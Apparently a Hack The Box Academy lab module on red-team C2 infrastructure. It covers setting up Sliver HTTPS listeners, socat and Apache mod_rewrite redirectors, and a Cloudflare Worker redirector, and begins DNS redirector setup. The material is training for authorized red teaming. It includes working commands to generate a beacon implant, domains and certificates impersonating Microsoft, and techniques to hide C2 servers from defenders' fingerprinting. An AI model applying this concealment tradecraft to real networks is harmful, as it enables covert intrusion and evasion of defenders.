| `rti-redir-http` | DHCP | `172.16.0.20` | SSH | `htb-student` | `redteaminfra` |
| `DC01` | - | `172.16.10.10` | - | - | - |
| `WRK01` | DHCP | `172.16.10.20` | RDP | `GREYCLIFFBANK\e.jones` | `Greycliff2026!` |
| `rti-blue-team` | DHCP | `172.16.10.40` | - | - | - |
| `rti-ns` | DHCP | `172.16.53.53` | [Web](http://10.129.245.217:5380) | `htb-student` | `redteaminfra` |

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> Our lab has no internet access, so throughout this module we will be "registering" domains with our internal nameserver (<code>rti-ns</code>), which is running <a href="https://technitium.com/dns/">Technitium DNS Server</a>. A link to the web UI as well as credentials can be found in the table above.
    </p>
  </div>
</div>

## Domain Registration

When choosing a domain for `HTTPS C2` traffic, we want a domain which the compromised machine would plausibly send frequent requests to. For example, an `update server` or a `telemetry endpoint`. In this section we will use the domain `edge.windows-update.htb`, but you are free to choose any name you would like to use.

To register the domain, log into the `nameserver's web UI` and create a new `primary zone` called `windows-update.htb`:

![](images/module-544-027.png)

Within the zone, create the following `A` record, pointing the `edge` subdomain to our redirector (`rti-redir-http`).

| Name | Type | TTL | Data |
| -- | -- | -- | -- |
| `edge` | `A` | `3600` | `172.16.0.20` |

You can check that it is configured correctly by RDPing into `WRK01` and running `nslookup`.

```shell
xfreerdp /v:10.129.203.180 /d:ad.greycliffbank.com /u:'e.jones' /p:'Greycliff2026!' /dynamic-resolution
```

![](images/module-544-028.png)

## Sliver HTTPS Listener

With our domain configured, let us start an `HTTPS listener` on our Sliver server (`rti-sliver`). The listener needs its own TLS certificate, but since targets will never interact with it directly, a self-signed certificate works fine.

First, log into the Sliver server and create an operator profile.

```shell
sudo -s
/root/sliver-server
                                                
.------..------..------..------..------..------.
|S.--. ||L.--. ||I.--. ||V.--. ||E.--. ||R.--. |
| :/\: || :/\: || (\/) || :(): || (\/) || :(): |
| :\/: || (__) || :\/: || ()() || :\/: || ()() |
| '--'S|| '--'L|| '--'I|| '--'V|| '--'E|| '--'R|
`------'`------'`------'`------'`------'`------'
                                                
All hackers gain first strike
[*] Server v1.7.9 - 6cf3ad78bdc6eed799186194e6f4e6fd662dcd8c
[*] Welcome to the sliver shell, please type 'help' for options

[server] sliver > new-operator -n htb-student -P all -l 10.129.245.240

[*] Generating new client certificate, please wait ... 
[*] Saved new client config to: /home/htb-student/htb-student_10.129.245.240.cfg
```

Then from `pwnbox` or from your own machine, generate a self-signed certificate with any subject you like. The example below uses `CN=sliver`, making it immediately obvious if a request reaches the C2 listener directly instead of through the redirector.

```shell
openssl req -x509 -newkey rsa:2048 -keyout sliver.key -out sliver.crt -days 365 -nodes -subj "/CN=sliver"
.+......+......+...+.....+......+....+.........+..+++++++++++++++++++++++++++++++++++++++*.+.........+.....+.+.........+......+...+..+.+..............+.+............+.....+.......+...+..+......+...+.+...........+....+.....+.+++++++++++++++++++++++++++++++++++++++*...+..+.+..+.+.....+......+.+.....+....+......+..+............................+...+......+.........+..+..........+..+......+....+......+......+.....+....+..+....+........+..............................+.+..............+......+...............+....+..+...+............+.........+.+...+...++++++
.........+......+.+.....+...+.+..................+...+.................+++++++++++++++++++++++++++++++++++++++*....+....+...+..+++++++++++++++++++++++++++++++++++++++*....+...+.......+...+......+..+.......+...+.....+...+.......+..+......+.+.....+...+.+..+..........+.....+....+......+...............+...+.........+............+........+.......+...+.....+......+.........+.......+...+............+.....+.+..................+......+........+...+....+......+...+......+.....+...+.+...........+.+........+....+...........+.++++++
-----
```

With the self-signed certificate generated, connect to the Sliver server using the operator profile generated earlier. Then, start a new `HTTPS listener` for the domain pointing at the redirector (`edge.windows-update.htb`).

```shell
./sliver-client --config htb-student.cfg 
                                                    
 ███████╗██╗     ██╗██╗   ██╗███████╗██████╗ 
 ██╔════╝██║     ██║██║   ██║██╔════╝██╔══██╗
 ███████╗██║     ██║██║   ██║█████╗  ██████╔╝
 ╚════██║██║     ██║╚██╗ ██╔╝██╔══╝  ██╔══██╗
 ███████║███████╗██║ ╚████╔╝ ███████╗██║  ██║
 ╚══════╝╚══════╝╚═╝  ╚═══╝  ╚══════╝╚═╝  ╚═╝
                                                    
All hackers gain indestructible
[*] Server v1.7.9 - 6cf3ad78bdc6eed799186194e6f4e6fd662dcd8c
[*] Welcome to the sliver shell, please type 'help' for options

[*] Check for updates with the 'update' command

[10.129.245.240] sliver > https -d edge.windows-update.htb -l 443 -c sliver.crt -k sliver.key

[*] Starting HTTPS edge.windows-update.htb:443 listener ...

[*] Successfully started job #1
```

In our lab, all machines are on the same subnet (`172.16.0.0/16`) and can reach each other. In a real-world setup, the Sliver server would be in a private network and unreachable from the internet, as we discussed a couple sections ago. In place of this, we will set up `iptables` rules that make it so that the Sliver server only accepts `443/tcp` traffic from the `HTTPS redirector`, and drops everything else.

```shell
iptables -A INPUT -p tcp --dport 443 -s 172.16.0.20 -j ACCEPT
iptables -A INPUT -p tcp --dport 443 -j DROP
iptables -L -n -v --line-numbers
Chain INPUT (policy ACCEPT 4 packets, 312 bytes)
num   pkts bytes target     prot opt in     out     source               destination         
1        0     0 ACCEPT     tcp  --  *      *       172.16.0.20          0.0.0.0/0            tcp dpt:443
2        0     0 DROP       tcp  --  *      *       0.0.0.0/0            0.0.0.0/0            tcp dpt:443

Chain FORWARD (policy ACCEPT 0 packets, 0 bytes)
num   pkts bytes target     prot opt in     out     source               destination         

Chain OUTPUT (policy ACCEPT 4 packets, 420 bytes)
num   pkts bytes target     prot opt in     out     source               destination
```

We can check that the firewall rules are configured correctly by attempting to reach the Sliver HTTPS listener directly from `pwnbox` (or our machine). Because direct traffic is dropped, the request should time out.

```shell
curl -k -v -m 3 https://10.129.245.240
*   Trying 10.129.245.240:443...
* Connection timed out after 3002 milliseconds
* closing connection #0
curl: (28) Connection timed out after 3002 milliseconds
```

Conversely, a request sent from the HTTPS redirector (`rti-redir-http`) should connect successfully and return the `self-signed certificate` from earlier.

```shell
curl -k -v https://172.16.0.10
...SNIP...
* Server certificate:
*  subject: CN=sliver
*  start date: Nov 30 22:43:36 2026 GMT
*  expire date: Nov 30 22:43:36 2027 GMT
*  issuer: CN=sliver
*  SSL certificate verify result: self signed certificate (18), continuing anyway.
> GET / HTTP/1.1
> Host: 172.16.0.10
> User-Agent: curl/7.68.0
> Accept: */*
> 
* TLSv1.3 (IN), TLS handshake, Newsession Ticket (4):
* Mark bundle as not supporting multiuse
< HTTP/1.1 404 Not Found
< Cache-Control: no-store, no-cache, must-revalidate
< Date: Mon, 30 Nov 2026 22:45:42 GMT
< Content-Length: 0
< 
* Connection #0 to host 172.16.0.10 left intact
```

#### HTTP C2 Profile

Most C2 frameworks allow operators to `modify and shape HTTP traffic` sent to and from the C2 server. In `Sliver`, this is handled through [C2 profiles](https://sliver.sh/docs/?name=HTTPS+C2#modifying-c2-traffic). Setting up an effective redirector requires knowing what legitimate C2 traffic looks like, so that it can be separated from other requests and proxied appropriately.

You can export the default C2 profile from Sliver with the following command:

```shell
[10.129.245.240] sliver > c2profiles export -f http.json

defaultC2 profile exported to http.json
```

Taking a look at the profile, we can see it is a `JSON document` with many configuration options that allow us to modify the headers, URL parameters, paths, files, and extensions to be used by the implant, as well as headers and cookies to be sent in server responses. Sliver [procedurally generates](https://sliver.sh/docs/?name=HTTPS%20C2#procedural-http-c2) HTTP requests based on the configuration, meaning each request has randomized URLs, query arguments, body data, and file extensions/paths.

```json
{
  "implant_config": {
    "user_agent": "",
    "chrome_base_version": 106,
    "macos_version": "10_15_7",
    "nonce_query_args": "abcdefghijklmnopqrstuvwxyz",
    "url_parameters": null,
    "headers": null,
    "nonce_query_length": 1,
    "nonce_mode": "UrlParam",
    "max_files": 4,
    "min_files": 2,
    "max_paths": 4,
    "min_paths": 2,
    "max_path_length": 4,
    "min_path_length": 2,
    "extensions": [
      "js",
      "",
      "php"
 ],
    "files": [
      "bootstrap",
      "bootstrap.min",
      "jquery.min",
      ...SNIP...
 ],
    "paths": [
      "js",
      "umd",
      "assets",
      ...SNIP...
 ]
 },
  "server_config": {
    "random_version_headers": false,
    "headers": [
 {
        "name": "Cache-Control",
        "value": "no-store, no-cache, must-revalidate",
        "probability": 100,
        "method": "GET"
 }
 ],
    "cookies": [
      "JSESSIONID",
      "rememberMe",
      "authToken",
      ...SNIP...
 ]
 }
}
```

For this section, we will keep it simple. Copy the default profile into a new file, and make the following changes:

- Set the value of `user_agent` to `HackTheBox`
- Set the value of `extensions` to `["js", "html", "png", "php"]`

```shell
cp http.json hackthebox.json
vim hackthebox.json
```

After you have made the changes, go ahead and import the new profile into Sliver with the `c2profiles import` command, and call the new profile `hackthebox`. You can verify the profile is loaded by running `c2profiles` and it should show up in the list.

```shell
[10.129.245.240] sliver > c2profiles import -f hackthebox.json -n hackthebox
[10.129.245.240] sliver > c2profiles

┃ Select a c2 profile
┃ > default
┃   hackthebox

↑ up • ↓ down • / filter • enter submit
```

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> Default profiles are known to and fingerprinted by defenders just like default certificates are. In a real engagement, you should modify the profile to emulate the traffic of a plausible application.
    </p>
  </div>
</div>

## Dumb Pipe Redirector: Socat

The simplest possible redirector we can use, is a so-called `dumb pipe` that proxies everything it receives to the Sliver server. With [socat](http://www.dest-unreach.org/socat/), this can be done with a one-liner. SSH into the redirector server (`rti-redir-http`) and run the following command:

```shell
socat TCP4-LISTEN:443,fork,reuseaddr TCP4:172.16.0.10:443
```

If you generate a beacon now (pointed at the redirector) and run it on `WRK01`, you should see a beacon check in:

```shell
[10.129.245.240] sliver > generate beacon -a amd64 -f exe -o windows -b https://edge.windows-update.htb -S 15 -J 5 -l -C hackthebox

[*] Generating new windows/amd64 beacon implant binary (15s)
[!] Symbol obfuscation is disabled
[*] Build completed in 2m5s
[*] Implant saved to /home/william/Sliver/AVERAGE_EVOLUTION.exe

[10.129.245.240] sliver > jobs

 ID   Name    Protocol   Port   Domains                 
==== ======= ========== ====== =========================
 1    https   tcp        443    edge.windows-update.htb

[*] Beacon 58795749 AVERAGE_EVOLUTION - 172.16.0.20:54430 (WRK01) - windows/amd64 - Mon, 30 Nov 2026 14:52:41 PST

[10.129.245.240] sliver > use

[*] Active beacon AVERAGE_EVOLUTION (58795749-4ded-405c-90c5-8e94f010c135)

[10.129.245.240] sliver (AVERAGE_EVOLUTION) > info

         Beacon ID: 58795749-4ded-405c-90c5-8e94f010c135
              Name: AVERAGE_EVOLUTION
          Hostname: WRK01
              UUID: 53aa3942-8e16-275d-1108-756c8f68d19f
          Username: GREYCLIFFBANK\e.jones
               UID: S-1-5-21-3308295626-2485611947-203555771-1107
               GID: S-1-5-21-3308295626-2485611947-203555771-513
               PID: 3952
                OS: windows
           Version: 10 build 19044 x86_64
            Locale: en-US
              Arch: amd64
         Active C2: https://edge.windows-update.htb
    Remote Address: 172.16.0.20:54430
         Proxy URL: 
          Interval: 15s
            Jitter: 5s
     First Contact: Mon Nov 30 14:52:41 PST 2026 (15s ago)
      Last Checkin: Mon Nov 30 14:52:42 PST 2026 (14s ago)
      Next Checkin: Mon Nov 30 14:52:59 PST 2026 (in 3s)
```

Although they work, the problem with `dumb pipes`, is that they proxy `everything`. Even though our Sliver server's IP address is now hidden from the target, nothing else is. Try sending a request to the redirector domain from `pwnbox`, and you will see the self-signed Sliver certificate. Defenders use various fingerprinting techniques to identify C2 servers, such as [JARM](https://github.com/salesforce/jarm) and [JA4Scan](https://foxio.io/blog/introducing-ja4scan-active-server-fingerprinting-for-tls-and-quic), and would quickly mark our redirector as a Sliver C2 server.

```shell
echo "10.129.245.219 edge.windows-update.htb" >> /etc/hosts
curl -k -v https://edge.windows-update.htb
...SNIP...
* Server certificate:
*   subject: CN=sliver
*   start date: Nov 30 22:43:36 2026 GMT
*   expire date: Nov 30 22:43:36 2027 GMT
*   issuer: CN=sliver
*   Certificate level 0: Public key type RSA (2048/112 Bits/secBits), signed using sha256WithRSAEncryption
*  SSL certificate verification failed, continuing anyway!
* Established connection to edge.windows-update.htb (10.129.245.219 port 443) from 10.10.16.12 port 41114 
* using HTTP/1.x
> GET / HTTP/1.1
> Host: edge.windows-update.htb
> User-Agent: curl/8.18.0
> Accept: */*
> 
* Request completely sent off
* TLSv1.3 (IN), TLS handshake, Newsession Ticket (4):
< HTTP/1.1 404 Not Found
< Cache-Control: no-store, no-cache, must-revalidate
< Date: Mon, 30 Nov 2026 22:53:43 GMT
< Content-Length: 0
< 
* Connection #0 to host edge.windows-update.htb:443 left intact
```

## Obtaining a TLS/SSL Certificate

To further obfuscate our Sliver server, we will terminate TLS at our redirector and then create a new connection to the server. To do this, our redirector will need its own certificate. In a real world engagement, we would obtain a trusted certificate from a certificate authority such as [Let's Encrypt](https://letsencrypt.org/), using a tool like [certbot](https://certbot.eff.org/).

```shell
certbot certonly --standalone -d client.rti-1.com -n --register-unsafely-without-email --agree-tos
Saving debug log to /var/log/letsencrypt/letsencrypt.log
Account registered.
Requesting a certificate for client.rti-1.com

Successfully received certificate.
Certificate is saved at: /etc/letsencrypt/live/client.rti-1.com/fullchain.pem
Key is saved at:         /etc/letsencrypt/live/client.rti-1.com/privkey.pem
This certificate expires on 2027-02-16.
...SNIP...

openssl x509 -noout -text -in /etc/letsencrypt/live/client.rti-1.com/fullchain.pem
Certificate:
 Data:
 Version: 3 (0x2)
 Serial Number:
 06:ee:0f:4a:1c:03:64:fb:e6:19:89:82:d0:aa:dd:12:12:1d
 Signature Algorithm: ecdsa-with-SHA384
 Issuer: C=US, O=Let's Encrypt, CN=YE1
 Validity
 Not Before: Nov 18 22:26:29 2026 GMT
 Not After : Feb 16 22:26:28 2027 GMT
 Subject: CN=client.rti-1.com
...SNIP...
```

A few important points to remember when generating `Let's Encrypt` certificates:

- Do not attach a personal or company `email address`. The tool has a `--register-unsafely-without-email` option that allows you to request certificates without providing an email address.
- Certificate lifetimes are `short`. By default, certificates issued by `Let's Encrypt` are only valid for 90 days, and they are planning on [cutting this to 45 by 2028](https://letsencrypt.org/2025/12/02/from-90-to-45). This is fine, it just means you must set up automatic renewal or keep track of certificate expiration dates.
- `Let's Encrypt` has multiple [rate limits](https://letsencrypt.org/docs/rate-limits/). If you set up automatic infrastructure deployment (as we will later in this module), it is important not to request a new certificate each time.

Since we have no internet access or ACME server in this lab, we will generate another self-signed certificate on the `HTTP redirector`:

```shell
openssl req -x509 -newkey rsa:2048 -keyout /etc/ssl/private/edge.windows-update.htb.key -out /etc/ssl/certs/edge.windows-update.htb.crt -days 365 -nodes -subj "/C=US/ST=WA/L=Redmond/O=Microsoft Corporation/CN=edge.windows-update.htb"
Generating a RSA private key
.......................................................+++++
...........+++++
writing new private key to '/etc/ssl/private/edge.windows-update.htb.key'
-----
```

Next, we will update our `socat` command to terminate TLS and open a new connection to the Sliver server:

```shell
cat /etc/ssl/private/edge.windows-update.htb.key /etc/ssl/certs/edge.windows-update.htb.crt > /etc/ssl/edge.windows-update.htb.pem
chmod 600 /etc/ssl/edge.windows-update.htb.pem
socat openssl-listen:443,cert=/etc/ssl/edge.windows-update.htb.pem,verify=0,reuseaddr,fork openssl:172.16.0.10:443,verify=0
```

Now, requests to the redirector should look like this:

```shell
curl -k -v https://edge.windows-update.htb
...SNIP...
* Server certificate:
*   subject: C=US; ST=WA; L=Redmond; O=Microsoft Corporation; CN=edge.windows-update.htb
*   start date: Nov 30 22:54:11 2026 GMT
*   expire date: Nov 30 22:54:11 2027 GMT
*   issuer: C=US; ST=WA; L=Redmond; O=Microsoft Corporation; CN=edge.windows-update.htb
*   Certificate level 0: Public key type RSA (2048/112 Bits/secBits), signed using sha256WithRSAEncryption
*  SSL certificate verification failed, continuing anyway!
* Established connection to edge.windows-update.htb (10.129.245.219 port 443) from 10.10.16.12 port 47524 
* using HTTP/1.x
> GET / HTTP/1.1
> Host: edge.windows-update.htb
> User-Agent: curl/8.18.0
> Accept: */*
> 
* Request completely sent off
* TLSv1.3 (IN), TLS handshake, Newsession Ticket (4):
* TLSv1.3 (IN), TLS handshake, Newsession Ticket (4):
< HTTP/1.1 404 Not Found
< Cache-Control: no-store, no-cache, must-revalidate
< Date: Mon, 30 Nov 2026 22:54:39 GMT
< Content-Length: 0
< 
* Connection #0 to host edge.windows-update.htb:443 left intact
```

We can see that we are still reaching the Sliver listener based on the `404 Not Found` response, but the `edge.windows-update.htb` certificate is presented instead.
This is already a big improvement, however `every request still reaches the Sliver server`, including those sent by blue teams and scanners.

## Smart/Filtering Redirector: Apache

The next step is to introduce some logic into our redirector so that only legitimate C2 traffic is proxied to Sliver. [Apache](https://httpd.apache.org/) with [mod_rewrite](https://httpd.apache.org/docs/current/mod/mod_rewrite.html) has been the go-to setup to achieve this, largely thanks to [bluescreenofjeff's](https://bluescreenofjeff.com/) excellent [series of posts](https://bluescreenofjeff.com/2018-04-12-https-payload-and-c2-redirectors/) on `C2 redirectors`, but other HTTP servers such as [nginx](https://nginx.org/) and [Caddy](https://caddyserver.com/) are equally capable and increasingly popular.

The idea of a `smart redirector` is simple. We define a set of conditions ([RewriteCond](https://httpd.apache.org/docs/current/mod/mod_rewrite.html#rewritecond)) that legitimate C2 traffic meets, then proxy such traffic ([RewriteRule](https://httpd.apache.org/docs/current/mod/mod_rewrite.html#rewriterule)) to the `Sliver server`. Everything else is redirected to a decoy website to maintain the appearance of a legitimate website (e.g., for categorization purposes).

The `mod_rewrite` syntax can be somewhat confusing at first, but generally speaking, it is:

```apache
# Enable the rewrite engine
RewriteEngine On

# Define conditions
# Relevant flags are:
# - NC = Ignore case
# - OR = Logical OR, as opposed to the default logical AND
RewriteCond TestString CondPattern [flags]

# Redirect/proxy traffic
# Relevant flags are:
# - P = Proxy
# - R = Redirect
# - L = Last rule
RewriteRule Pattern Substitution [flags]
```

To turn our `dumb pipe` redirector into a `smart/filtering` redirector, let us go ahead and enable `Apache2` on the server.

```shell
systemctl enable --now apache2
Synchronizing state of apache2.service with SysV service script with /lib/systemd/systemd-sysv-install.
Executing: /lib/systemd/systemd-sysv-install enable apache2
Created symlink /etc/systemd/system/multi-user.target.wants/apache2.service → /lib/systemd/system/apache2.service.
```

Next, create a new site configuration (`/etc/apache2/sites-available/redir.conf`) with the following contents. Make sure to update the domains, certificate file paths, conditions, and decoy website if you chose any values other than the ones in this section:

```apache
<VirtualHost *:80>
  ServerName edge.windows-update.htb
  Redirect permanent / https://edge.windows-update.htb
</VirtualHost>

<VirtualHost *:443>
  ServerName edge.windows-update.htb

  ErrorLog ${APACHE_LOG_DIR}/error.log
  CustomLog ${APACHE_LOG_DIR}/access.log combined

  SSLEngine On
  SSLCertificateFile /etc/ssl/certs/edge.windows-update.htb.crt
  SSLCertificateKeyFile /etc/ssl/private/edge.windows-update.htb.key

  SSLProxyEngine On
  SSLProxyVerify none
  SSLProxyCheckPeerCN off
  SSLProxyCheckPeerName off
  ProxyPreserveHost On

  # Enable the rewrite engine
  RewriteEngine On
  # Check for the expected user agent
  RewriteCond %{HTTP_USER_AGENT} "^HackTheBox$" [NC]
  # Check for the expected file extensions
  RewriteCond %{REQUEST_URI} "\.(js|html|png|php)" [NC]
  # Check for the expected request methods
  RewriteCond %{REQUEST_METHOD} "^(GET|POST)$"
  # Forward traffic that matches all rules above to the Sliver server
  RewriteRule ^.*$ "https://172.16.0.10%{REQUEST_URI}" [P,L]
  # Redirect everything else to a decoy website
  RewriteRule ^.*$ "https://www.microsoft.com/" [R=302,L]
</VirtualHost>
```

Now, enable the site, validate the syntax with [apachectl](https://httpd.apache.org/docs/current/programs/apachectl.html), and reload the `apache2` service.

```shell
a2ensite redir
Enabling site redir.
To activate the new configuration, you need to run:
 systemctl reload apache2
apachectl configtest
AH00558: apache2: Could not reliably determine the server's fully qualified domain name, using dead:beef::250:56ff:feb9:fe5f. Set the 'ServerName' directive globally to suppress this message
Syntax OK
systemctl reload apache2
```

We can verify that "random visitors" are sent to the decoy website, in this case the [Microsoft homepage](https://www.microsoft.com) since our redirector is meant to appear like a `Windows update endpoint`:

```shell
curl -k -v https://edge.windows-update.htb
...SNIP...
* Server certificate:
*   subject: C=US; ST=WA; L=Redmond; O=Microsoft Corporation; CN=edge.windows-update.htb
*   start date: Nov 30 22:54:11 2026 GMT
*   expire date: Nov 30 22:54:11 2027 GMT
*   issuer: C=US; ST=WA; L=Redmond; O=Microsoft Corporation; CN=edge.windows-update.htb
*   Certificate level 0: Public key type RSA (2048/112 Bits/secBits), signed using sha256WithRSAEncryption
*  SSL certificate verification failed, continuing anyway!
* Established connection to edge.windows-update.htb (10.129.245.219 port 443) from 10.10.16.12 port 36552 
* using HTTP/1.x
> GET / HTTP/1.1
> Host: edge.windows-update.htb
> User-Agent: curl/8.18.0
> Accept: */*
> 
* Request completely sent off
* TLSv1.3 (IN), TLS handshake, Newsession Ticket (4):
* TLSv1.3 (IN), TLS handshake, Newsession Ticket (4):
< HTTP/1.1 302 Found
< Date: Mon, 30 Nov 2026 22:56:16 GMT
< Server: Apache/2.4.41 (Ubuntu)
< Location: https://www.microsoft.com/
< Content-Length: 300
< Content-Type: text/html; charset=iso-8859-1
< 
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>302 Found</title>
</head><body>
<h1>Found</h1>
<p>The document has moved <a href="https://www.microsoft.com/">here</a>.</p>
<hr>
<address>Apache/2.4.41 (Ubuntu) Server at edge.windows-update.htb Port 443</address>
</body></html>
* Connection #0 to host edge.windows-update.htb:443 left intact
```

At the same time, a request that matches all the rules defined in the site configuration file will be proxied to the Sliver listener (as indicated by the `404 Not Found` response).

```shell
curl -k -v -H "User-Agent: HackTheBox" https://edge.windows-update.htb/xyz.php
...SNIP...
* Server certificate:
*   subject: C=US; ST=WA; L=Redmond; O=Microsoft Corporation; CN=edge.windows-update.htb
*   start date: Nov 30 22:54:11 2026 GMT
*   expire date: Nov 30 22:54:11 2027 GMT
*   issuer: C=US; ST=WA; L=Redmond; O=Microsoft Corporation; CN=edge.windows-update.htb
*   Certificate level 0: Public key type RSA (2048/112 Bits/secBits), signed using sha256WithRSAEncryption
*  SSL certificate verification failed, continuing anyway!
* Established connection to edge.windows-update.htb (10.129.245.219 port 443) from 10.10.16.12 port 51514 
* using HTTP/1.x
> GET /xyz.php HTTP/1.1
> Host: edge.windows-update.htb
> Accept: */*
> User-Agent: HackTheBox
> 
* Request completely sent off
* TLSv1.3 (IN), TLS handshake, Newsession Ticket (4):
* TLSv1.3 (IN), TLS handshake, Newsession Ticket (4):
< HTTP/1.1 404 Not Found
< Date: Mon, 30 Nov 2026 22:56:34 GMT
< Server: Apache/2.4.41 (Ubuntu)
< Cache-Control: no-store, no-cache, must-revalidate
< Content-Length: 0
< 
* Connection #0 to host edge.windows-update.htb:443 left intact
```

With the Apache2 redirector confirmed working, you should be able to run the implant again and see a connection (or if the implant was already running, you should eventually see a reconnection, unless you changed the default reconnection attempt configuration, which is `1,000 reconnection attempts, once per minute`).

<div class="card bg-light mb-6">
    <div class="card-body">
        <p class="mb-0"><strong>Note:</strong> If you are not able to get the implant to connect via the Apache2 redirector, make sure to reference the <code>access/error logs</code> on the redirector server. Look for implant requests that were redirected instead of proxied, which would imply that one or more of your conditions do not match the expected traffic.</p>
    </div>
</div>

## Managed (CDN/Serverless) Redirector: Cloudflare Worker

Although this cannot be practiced in our lab, it is important to mention `managed redirectors` as well, as these are becoming more common. Services such as [Azure Front Door](https://azure.microsoft.com/en-us/products/frontdoor), [AWS CloudFront](https://aws.amazon.com/cloudfront/), or [Cloudflare Workers](https://www.cloudflare.com/products/workers/) can all be configured to sit in front of our Sliver server, or even in front of another redirector, giving us the advantage of a `trustworthy domain/IP address` for targets to reach out to, which are much harder for defenders to block without causing other legitimate services to break.

Similar to the regular VPS redirector, it is important that downstream redirectors or the C2 server only accept traffic from the managed redirector, e.g., via an `IP range or a secret header` added by the CDN, because otherwise defenders can bypass the redirector and connect to the C2 server directly again.

To set up a [Cloudflare Worker](https://www.cloudflare.com/products/workers/), for example, to be used as a redirector, you first need to create a [Cloudflare](https://cloudflare.com/) account. On your dashboard, you want to select `Build > Compute > Workers & Pages` and then `Create Application`. A good place to start is with the `Hello World` template. Note the `*.workers.dev` domain.

![](images/module-544-029.png)

Once the worker has been deployed, you can modify the logic by clicking the `Edit Code` button in the top right corner of the dashboard and replace it with something like this:

```js
export default {
    async fetch(request, env) {
        const target = new URL(request.url);
        const ua = request.headers.get("User-Agent") || "";

        if (
            ua.match("HackTheBox") &&
            target.toString().match("\.(html|js|php|png)") &&
            request.method.match("(GET|POST)")
        ) {
            target.protocol = "https:";
            target.hostname = "edge.windows-update.htb";
            target.port = "443";

            const headers = new Headers(request.headers);
            headers.set("X-Cloudflare", "54993875db6d8f837f2afdf159746486");

            return fetch(target, {
                method: request.method,
                headers,
                body: request.body,
                redirect: "manual",
            });
        }

        return Response.redirect("https://www.microsoft.com/", 302);
    },
};
```

In the code above we run the same checks for expected `user agent`, `file extensions`, and `request method`. If the request passes the checks, we set an `X-Cloudflare` header before proxying traffic to the downstream redirector. To make sure the redirector only accepts traffic from the `Cloudflare Worker`, we could add the following condition to the site configuration:

```apache
RewriteCond %{HTTP:X-Cloudflare} "^54993875db6d8f837f2afdf159746486$"
```

Another way would be to explicitly allowlist [Cloudflare's IP ranges](https://www.cloudflare.com/ips/), which are made public.

---
## Exercise

Set up an `Apache2` redirector as shown in this section, using whatever domain you want. Make sure that only `legitimate C2 traffic` is forwarded to the Sliver server, and `all other requests` are redirected to `https://academy.hackthebox.com`. 

Once you have confirmed everything is set up correctly by running an implant on `WRK01`, send a request to the challenge API (`rti-blue-team`) as shown below. The `"blue team"` will perform some checks, and if your redirector is set up correctly, you will get a flag in the response.

```shell
curl http://10.129.245.249:5000/challenge --json '{"id":1, "url":"https://edge.windows-update.htb"}'
{"flag":"97d9f6f8270a54d888e98b4dec1867ea"}
```

If any checks fail, you will receive an error message with a hint to point you in the right direction.

```shell
curl http://10.129.245.249:5000/challenge --json '{"id":1, "url":"https://edge.windows-update.com"}'
{"error":"...SNIP..."}
```


# DNS Redirectors
---

In the previous section, we looked at setting up three different kinds of `HTTPS redirectors` in front of `Sliver`. In this section, we will set up our next piece of infrastructure, which is a `DNS redirector` in front of a `Sliver DNS listener`. The objective, once again, is making sure targets `never interact with the C2 server directly`.

![](images/module-544-030.png)

#### Why DNS?

`DNS` is not known to be a protocol for transferring large amounts of data quickly, so why would we use it for C2 traffic? The main advantage is that `DNS resolution almost always works`, even in heavily restricted networks. Many organizations block clients from sending DNS traffic (`53/udp, 53/tcp`) directly to the internet, but they still have to let their own resolvers look up external domains. Because DNS is `recursive`, a query for a subdomain of our domain is forwarded through those resolvers until it reaches `our authoritative name server`, so our implant never needs to talk to the internet directly.

The downside, of course, is that each query can carry only a small amount of data, depending on the lookup type, so large tasks and/or file transfers require many queries, which can take a long time and quickly stand out to defenders.

Sliver's own documentation says that its `DNS C2` is [designed for speed over stealth](https://sliver.sh/docs/?name=DNS+C2), and that it is `"easy to detect if you look"`. For that reason, if DNS is ever used as a communication channel, it is better if it is used with implants that check in rarely, and carry almost no traffic, e.g., long-term tiers as a backup channel for regaining access.

#### Lab Reference

Once again, the `names`, `IP addresses`, and `credentials` for this section's VMs are listed in the table below. `Note that the broader set of VMs is the same as in the previous section`, so you should not have to respawn/reconfigure anything, assuming you left the VMs running.

| Name | IP | Internal IP | Access | User | Password |
| -- | -- | -- | -- | -- | -- |
| `rti-sliver` | DHCP | `172.16.0.10` | SSH | `htb-student` | `redteaminfra` |
| `rti-redir-dns` | DHCP | `172.16.0.30` | SSH | `htb-student` | `redteaminfra` |
| `DC01` | - | `172.16.10.10` | - | - | - |
| `WRK01` | DHCP | `172.16.10.20` | RDP | `GREYCLIFFBANK\e.jones` | `Greycliff2026!` |
| `rti-ns` | DHCP | `172.16.53.53` | [Web](http://10.129.245.217:5380) | `htb-student` | `redteaminfra` |

## Domain Registration

When picking a domain for `DNS C2` traffic, we ideally want to choose something that would plausibly receive a lot of different DNS lookup requests. For that reason, we will go with the example of a `file hash lookup API`, which some vendors use DNS as a means of communication for (e.g., [Cymru Malware Hash Registry](https://hash.cymru.com/docs_dns)).

```shell
# Example: Looking up the MD5 and SHA256 hashes of a known WannaCry sample
# Ref: https://www.virustotal.com/gui/file/ed01ebfbc9eb5bbea545af4d01bf5f1071661840480439c6e5babe8e080e41aa

dig +short 84c82835a5d21bbcf75a61706d8ab549.hash.cymru.com TXT
# "[Unix Epoch] [AV hit %]"
"1731712678 56"

dig +short ed01ebfbc9eb5bbea545af4d01bf5f10.71661840480439c6e5babe8e080e41aa.hash.cymru.com A
# Positive result found
127.0.0.2
```

For queries to reach our redirector, we need to delegate it as the authoritative nameserver for either the root domain or a specific subdomain. In our example, we will delegate `h.vt-api.htb` to the redirector (`rti-redir-dns`). To start, create a new zone called `vt-api.htb` in the nameserver web UI, and then create the following records:

| Name | Type | TTL | Value |
| -- | -- | -- | -- |
| `ns` | `A` | `3600` | `172.16.0.30` |
| `h` | `NS` | `14400` | `ns.vt-api.htb` |

We are delegating a subdomain (`h.vt-api.htb`) rather than the whole domain, because in a real engagement it would let us keep `vt-api.htb` itself hosted at a normal DNS provider (e.g., [Cloudflare](https://cloudflare.com)), with a `decoy website`, `MX records`, etc., while allowing C2 traffic to go to our infrastructure.

## Sliver DNS Listener

Before we can set up a `DNS listener` on the Sliver server, we need to free up port `53`. On [Ubuntu](https://ubuntu.com/), both `53/tcp` and `53/udp` are occupied by [systemd-resolved](https://manpages.ubuntu.com/manpages/focal/man8/systemd-resolved.service.8.html) by default.

```shell
ss -tunlp | grep 53
